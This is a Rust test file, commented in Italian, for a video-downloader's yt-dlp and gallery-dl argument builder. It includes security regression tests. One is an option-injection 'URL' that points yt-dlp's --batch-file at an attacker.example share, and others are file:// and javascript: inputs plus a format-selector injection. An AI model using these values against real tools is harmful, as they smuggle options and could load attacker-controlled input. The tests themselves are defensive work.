//! T1 — Costruzione degli argomenti per yt-dlp / gallery-dl.
//! Ogni test descrive il comportamento CORRETTO: se fallisce, il bug c'e'.
use std::path::Path;
use vd_engine_tests::*;

fn data() -> &'static Path {
    Path::new("/tmp/vd-data")
}

/// T1.01 [CRITICO, sicurezza] Un "url" che inizia con "-" viene passato a
/// yt-dlp come ultima stringa SENZA separatore "--": yt-dlp lo interpreta
/// come opzione. Arriva da add_urls, dalla textarea, dal file importato e
/// dal protocollo vdl:// (che qualunque pagina del browser integrato puo'
/// chiamare con un <img src="https://vdl.localhost/add?u=...">).
#[test]
fn t1_01_url_che_inizia_con_trattino_non_diventa_opzione() {
    let s = test_settings();
    let evil = "--batch-file=\\\\attacker.example\\share\\x.txt";
    let a = build_args(&s, evil, data(), false);
    let pos_url = a.iter().position(|x| x == evil).unwrap();
    let separated = pos_url > 0 && a[pos_url - 1] == "--";
    assert!(
        separated,
        "l'url malevolo arriva a yt-dlp come opzione: ...{:?}",
        &a[a.len().saturating_sub(3)..]
    );
}

/// T1.02 [CRITICO] Solo http/https devono essere accettati come sorgente.
/// Oggi "file:///", "javascript:" e testo libero arrivano al motore.
#[test]
fn t1_02_schemi_non_http_rifiutati() {
    let s = test_settings();
    for bad in ["file:///C:/Windows/win.ini", "javascript:alert(1)", "ciao mondo"] {
        let a = build_args(&s, bad, data(), false);
        assert!(
            !a.iter().any(|x| x == bad),
            "url non valido inoltrato al motore: {bad}"
        );
    }
}

/// T1.03 [ALTO] Il file cookie estratto dal browser (Instagram ecc.) NON
/// viene passato a gallery-dl: il ramo "galleria" restituisce solo
/// --directory + url. I post privati/che richiedono login falliscono.
#[test]
fn t1_03_gallery_dl_riceve_i_cookie() {
    let mut s = test_settings();
    let ck = std::env::temp_dir().join("vd-cookies-instagram.txt");
    std::fs::write(&ck, "# Netscape HTTP Cookie File\n").unwrap();
    s.cookies_file = ck.to_string_lossy().to_string();
    let a = build_args(&s, "https://www.instagram.com/p/ABC/", data(), false);
    assert!(
        a.iter().any(|x| x == "--cookies"),
        "gallery-dl avviato senza cookie: {a:?}"
    );
}

/// T1.04 [MEDIO] Anche limite di velocita' e tentativi vengono ignorati
/// nel ramo gallery-dl.
#[test]
fn t1_04_gallery_dl_rispetta_limite_velocita() {
    let mut s = test_settings();
    s.speed_limit = "1M".into();
    let a = build_args(&s, "https://it.pinterest.com/pin/123/", data(), false);
    assert!(
        a.iter().any(|x| x == "--limit-rate" || x.starts_with("-r")),
        "limite di velocita' ignorato per gallery-dl: {a:?}"
    );
}

/// T1.05 [MEDIO] Codec e contenitore in conflitto producono un selettore
/// impossibile: codec VP9 + contenitore MOV => "bv*[vcodec^=avc1][vcodec^=vp9]".
/// Nessun formato soddisfa entrambi -> si ricade su "b" (qualita' bassa)
/// senza che l'utente lo sappia.
#[test]
fn t1_05_codec_e_contenitore_non_si_contraddicono() {
    let mut s = test_settings();
    s.codec = "vp9".into();
    s.container = "mov".into();
    let a = build_args(&s, "https://www.youtube.com/watch?v=x", data(), false);
    let f = &a[a.iter().position(|x| x == "-f").unwrap() + 1];
    let both = f.contains("vcodec^=vp9") && f.contains("vcodec^=avc1");
    assert!(!both, "selettore impossibile: {f}");
}

/// T1.06 [MEDIO] Quality / framerate non sono validati lato backend:
/// save_settings accetta qualsiasi stringa e finisce nel selettore -f.
#[test]
fn t1_06_framerate_validato() {
    let mut s = test_settings();
    s.framerate = "60]+ba/b[".into();
    let f = build_format(&s);
    assert!(
        !f.contains("60]+ba/b["),
        "valore non validato iniettato nel selettore: {f}"
    );
}

/// T1.07 [BASSO] "Numera i file" su un video singolo produce "NA - Titolo.mp4"
/// perche' %(playlist_index)s vale NA fuori dalle playlist.
#[test]
fn t1_07_numerazione_non_produce_na_sui_video_singoli() {
    let mut s = test_settings();
    s.number_files = true;
    let t = build_outtmpl(&s);
    assert!(
        t.contains("playlist_index&") || !t.contains("%(playlist_index)s - "),
        "template che genera 'NA - ' sui video singoli: {t}"
    );
}

/// T1.08 [MEDIO] "Salta i duplicati" usa un archivio DIVERSO per ogni url
/// (hash dell'url). Lo stesso video aperto da youtu.be e da youtube.com,
/// o prima singolo e poi dentro una playlist, viene riscaricato.
#[test]
fn t1_08_archivio_duplicati_condiviso() {
    let a = archive_path(data(), "https://youtu.be/dQw4w9WgXcQ", false);
    let b = archive_path(data(), "https://www.youtube.com/watch?v=dQw4w9WgXcQ", false);
    assert_eq!(a, b, "archivi separati: il duplicato non viene riconosciuto");
}

/// T1.09 [OK atteso] Caso base: video al meglio in mp4.
#[test]
fn t1_09_caso_base_video() {
    let s = test_settings();
    let a = build_args(&s, "https://www.youtube.com/watch?v=x", data(), false);
    assert!(a.contains(&"--newline".to_string()));
    assert!(a.contains(&"bv*+ba/b".to_string()));
    assert_eq!(a.last().unwrap(), "https://www.youtube.com/watch?v=x");
}

/// T1.10 [OK atteso] Modalita' audio: estrazione mp3 qualita' 0.
#[test]
fn t1_10_caso_base_audio() {
    let mut s = test_settings();
    s.download_mode = "audio".into();
    let a = build_args(&s, "https://soundcloud.com/a/b", data(), false);
    assert!(a.windows(2).any(|w| w[0] == "--audio-format" && w[1] == "mp3"));
}

/// T1.11 [BASSO] La modalita' "Immagini" scelta nella toolbar dirotta su
/// gallery-dl anche link YouTube/Vimeo, che gallery-dl non supporta:
/// l'utente riceve un errore criptico invece di un avviso.
#[test]
fn t1_11_modalita_immagini_su_sito_video() {
    let mut s = test_settings();
    s.download_mode = "images".into();
    let a = build_args(&s, "https://www.youtube.com/watch?v=x", data(), false);
    assert!(
        a.contains(&"--newline".to_string()),
        "link video mandato a gallery-dl in modalita' Immagini: {a:?}"
    );
}
